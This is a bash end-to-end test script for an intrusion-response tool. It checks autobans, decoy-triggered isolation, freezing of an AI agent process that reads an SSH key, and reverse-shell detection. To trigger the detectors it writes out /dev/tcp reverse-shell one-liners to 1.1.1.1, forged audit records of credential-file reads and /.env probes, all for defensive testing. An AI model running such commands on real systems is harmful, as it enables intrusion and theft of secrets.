#!/bin/bash
# Responder end to end in a throwaway container with its own network (NET_ADMIN only inside it). Run with
# --cap-add SYS_PTRACE, as the collector and responder units have (other users' /proc/PID/exe).
set -u
B=/opt/pahara; pass=0; fail=0
ok() { echo "PASS $*"; pass=$((pass+1)); }; no() { echo "FAIL $*"; fail=$((fail+1)); }
apt-get update -qq >/dev/null 2>&1 && apt-get install -y -qq nftables iproute2 procps >/dev/null 2>&1 || { echo "apt failed"; exit 1; }
useradd -r -M -s /usr/sbin/nologin pahara; useradd -u 1001 -M -s /bin/bash other
mkdir -p /etc/pahara /var/lib/pahara/watch /run/pahara /run/pahara-responder /var/log/audit /out /root/.ssh
cat >/etc/pahara/config.toml <<'C'
[mail]
username = "me@example.com"
to = ["me@example.com"]
[response]
isolate_allow_ssh_from = ["198.51.100.7"]
[autoban]
web_logs = ["/var/log/web.log"]
web_hits = 3
never = ["198.51.100.0/24"]
C
chmod 644 /etc/pahara/config.toml; touch /var/log/audit/audit.log /var/log/web.log
$B decoys install >/dev/null; D1=$(awk '$1=="pahara-decoy1"{print $3}' /var/lib/pahara/decoys)
chown -R pahara /var/lib/pahara/watch /out /run/pahara; chgrp pahara /var/lib/pahara /var/lib/pahara/decoys /run/pahara-responder; chmod 750 /var/lib/pahara /run/pahara-responder
# an old-layout ban table (IPv6 per address) must be rebuilt, not trip the first IPv6 ban
nft -f - <<'N'
table inet pahara {
  set banned4 { type ipv4_addr; flags timeout; }
  set banned6 { type ipv6_addr; flags timeout; }
}
N
$B responder >/tmp/responder.log 2>&1 &
setpriv --reuid=pahara --regid=pahara --clear-groups $B analyzer --outbox /out >/tmp/analyzer.log 2>&1 &
sleep 2; $B collector --tick 1 >/tmp/collector.log 2>&1 &
sleep 6
out() { timeout 5 bash -c 'exec 3<>/dev/tcp/1.1.1.1/80' 2>/dev/null; }
out && ok "outbound works before (sanity)" || no "no outbound even before isolation"
# --- autoban from web probes
for ip in 203.0.113.9 198.51.100.5 10.0.0.5 2001:db8:5:6::9 ::ffff:203.0.113.20; do for i in 1 2 3; do echo "$ip - - [14/Dec/2026:10:00:0$i +0000] \"GET /.env HTTP/1.1\" 404 0" >>/var/log/web.log; done; done
sleep 4
bans=$($B bans)
echo "$bans" | grep -q "203.0.113.9" && ok "3 web probes -> 203.0.113.9 banned (nftables, with timeout)" || no "not banned: [$bans] $(tail -2 /tmp/analyzer.log)"
echo "$bans" | grep "203.0.113.9" | grep -q "timeout 1h.*(web)" && ok "a web prober loses only the web ports, for an hour (shared addresses)" || no "web ban scope: [$bans]"
echo "$bans" | grep -q "198.51.100.5" && no "never-ban range was banned" || ok "never-ban range left alone"
echo "$bans" | grep -q "10.0.0.5" && no "private address banned" || ok "private address left alone"
echo "$bans" | grep -q "2001:db8:5:6::/64" && ok "IPv6 probe -> its whole /64 banned" || no "IPv6 /64 not banned: [$bans] $(tail -3 /tmp/responder.log)"
echo "$bans" | grep -q "203.0.113.20" && ! echo "$bans" | grep -q "ffff" && ok "IPv4-mapped address banned as plain IPv4" || no "mapped address: [$bans]"
$B unban 2001:db8:5:6::77 | grep -q "2001:db8:5:6::/64 let back in" && ok "unban by any address in the /64" || no "IPv6 unban"
$B unban 203.0.113.9 | grep -q "let back in" && ! $B bans | grep -q 203.0.113.9 && ok "unban works" || no "unban"
# --- only the analyzer's user may ask
setpriv --reuid=other --regid=other --clear-groups $B unban 203.0.113.10 2>&1 | grep -qi "unreachable\|denied" && ok "another user cannot use the responder" || no "another user reached the responder"
# --- break-in sign: decoy opened -> evidence, isolation, email
sleep 300 >/dev/null 2>&1 & SP=$!
printf 'type=SYSCALL msg=audit(1700000000.1:901): arch=c000003e syscall=257 success=yes exit=3 pid=%s auid=1001 uid=0 euid=0 comm="sleep" exe="/usr/bin/sleep" tty=pts0 key="pahara-decoy1"\ntype=EOE msg=audit(1700000000.1:901):\n' "$SP" >>/var/log/audit/audit.log
sleep 8
ls /var/lib/pahara/evidence/*.tar.gz >/dev/null 2>&1 && ok "evidence saved ($(ls /var/lib/pahara/evidence/*.tar.gz | head -1), mode $(stat -c %a /var/lib/pahara/evidence/*.tar.gz | head -1))" || no "no evidence"
tar -tzf /var/lib/pahara/evidence/*.tar.gz | grep -q "suspect.txt" && tar -xzOf /var/lib/pahara/evidence/*.tar.gz --wildcards '*/suspect.txt' | grep -q "sleep 300" && ok "evidence names the suspect process" || no "suspect missing from evidence"
nft list table inet pahara_isolate >/dev/null 2>&1 && [ -f /var/lib/pahara/ISOLATED ] && ok "machine isolated" || no "not isolated: $(tail -3 /tmp/responder.log)"
out && no "outbound still works while isolated" || ok "outbound cut while isolated"
timeout 3 bash -c 'exec 3<>/dev/tcp/127.0.0.1/9' 2>/dev/null; [ $? -ne 124 ] && ok "loopback still works" || no "loopback blocked"
grep -l "BREAK-IN SIGN: decoy file opened (network cut)" /out/* >/dev/null && grep -q "Evidence (root only)" /out/* && ok "email: what, the action and where the evidence is" || no "break-in email"
n1=$(grep -l "BREAK-IN SIGN" /out/* | wc -l)
printf 'type=SYSCALL msg=audit(1700000001.1:902): syscall=257 success=yes pid=7 auid=1001 uid=0 euid=0 exe="/usr/bin/cat" tty=pts0 key="pahara-decoy1"\ntype=EOE msg=audit(1700000001.1:902):\n' >>/var/log/audit/audit.log
sleep 20
[ "$(grep -l "BREAK-IN SIGN" /out/* | wc -l)" = "$n1" ] && grep -q "(already responded: already isolated)" /out/* && ok "a second sign does not act again" || no "second response"
$B release | grep -q lifted && ! nft list table inet pahara_isolate >/dev/null 2>&1 && out && ok "release restores the network" || no "release"
# --- an AI agent reaching for a key: frozen with everything under it; resume lets it go
mkdir -p /opt/bin; cp /bin/bash /opt/bin/claude
su other -c 'cp /bin/sleep /tmp/sshd; /opt/bin/claude -c "/tmp/sshd 300 & sleep 300 & wait"' >/dev/null 2>&1 &
sleep 2; AP=$(pgrep -x claude | head -1); KID=$(pgrep -P "$AP" sleep | head -1); FAKE=$(pgrep -P "$AP" sshd | head -1)
printf 'type=SYSCALL msg=audit(1700000002.1:903): arch=c000003e syscall=59 success=yes exit=0 ppid=%s pid=%s auid=1001 uid=1001 euid=1001 ses=4294967295 comm="cat" exe="/usr/bin/cat" tty=(none) key="exec"\ntype=EXECVE msg=audit(1700000002.1:903): argc=2 a0="cat" a1="/home/other/.ssh/id_rsa"\ntype=EOE msg=audit(1700000002.1:903):\n' "$AP" "$KID" >>/var/log/audit/audit.log
sleep 6
st() { awk '{print $3}' /proc/$1/stat 2>/dev/null; }
[ "$(st $AP)" = T ] && [ "$(st $KID)" = T ] && ok "agent reading a key -> agent and its child frozen" || no "agent not frozen: $(st $AP)/$(st $KID) $(tail -2 /tmp/responder.log) $(grep AGENT /var/lib/pahara/watch/events.log | tail -1)"
[ "$(st $FAKE)" = T ] && ok "a child calling itself sshd is frozen too (only the system's own sshd is spared)" || no "fake sshd escaped: $(st $FAKE)"
grep -q "AGENT STOPPED (reached for credentials" /var/lib/pahara/watch/events.log && ok "the freeze is reported with why" || no "no AGENT STOPPED alert"
$B agents | grep -q "FROZEN" && ok "pahara agents shows it frozen" || no "pahara agents: $($B agents 2>&1 | head -5)"
$B agents resume | grep -q "resumed claude" && [ "$(st $AP)" != T ] && ok "pahara agents resume lets it go" || no "resume: $(st $AP)"
kill "$AP" "$KID" "$FAKE" 2>/dev/null
# a pid that isn't an agent is never touched
sleep 300 & NP=$!
printf 'type=SYSCALL msg=audit(1700000003.1:904): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=%s auid=1001 uid=1001 euid=1001 comm="cat" exe="/usr/bin/cat" tty=(none) key="exec" pahara_agent=claude pahara_agent_pid=%s\ntype=EXECVE msg=audit(1700000003.1:904): argc=2 a0="cat" a1="/root/.aws/credentials"\ntype=EOE msg=audit(1700000003.1:904):\n' "$NP" "$NP" >>/var/log/audit/audit.log
sleep 5
[ "$(st $NP)" != T ] && ok "a forged agent tag cannot freeze a process that isn't an agent" || no "a non-agent was frozen"
kill $NP 2>/dev/null
# --- an ordinary user's reverse shell: an alert, never a response (nothing a normal user does may cut the
# machine off)
su other -c "bash -c 'exec 0<>/dev/tcp/1.1.1.1/80; sleep 60; :'" 2>/dev/null & UP=$!
sleep 5
grep -q "ALERT.*REVERSE SHELL.*as other" /var/lib/pahara/watch/events.log && [ ! -f /var/lib/pahara/ISOLATED ] && ok "an ordinary user's reverse shell -> alert, no isolation" || no "user reverse shell: isolated=$([ -f /var/lib/pahara/ISOLATED ] && echo yes) $(grep -a 'SHELL' /var/lib/pahara/watch/events.log | tail -2)"
pkill -u other bash 2>/dev/null; kill $UP 2>/dev/null
# --- a program whose file is gone, and root's shell driven over a connection it made
cp /usr/bin/sleep /opt/fl; /opt/fl 300 & FP=$!; sleep 1; rm /opt/fl
bash -c 'exec 0<>/dev/tcp/1.1.1.1/80; sleep 60; :' 2>/dev/null & RP=$!   # ':' keeps bash from exec-ing sleep
sleep 5
grep -q "PROGRAM RUNNING WITHOUT A FILE.*pid $FP" /var/lib/pahara/watch/events.log && ok "deleted program still running -> alert" || no "fileless program not seen"
grep -q "BREAK-IN SIGN: reverse shell" /var/lib/pahara/watch/events.log && grep -rq "1.1.1.1:80" /out && ok "shell on an outbound connection -> reverse shell, a break-in sign" || no "reverse shell not seen: $(grep -ai 'shell\|break-in' /var/lib/pahara/watch/events.log | tail -4)"
kill $FP $RP 2>/dev/null
echo "== $pass passed, $fail failed"; [ $fail = 0 ] || { echo "--- responder"; tail -5 /tmp/responder.log; echo "--- analyzer"; tail -5 /tmp/analyzer.log; exit 1; }
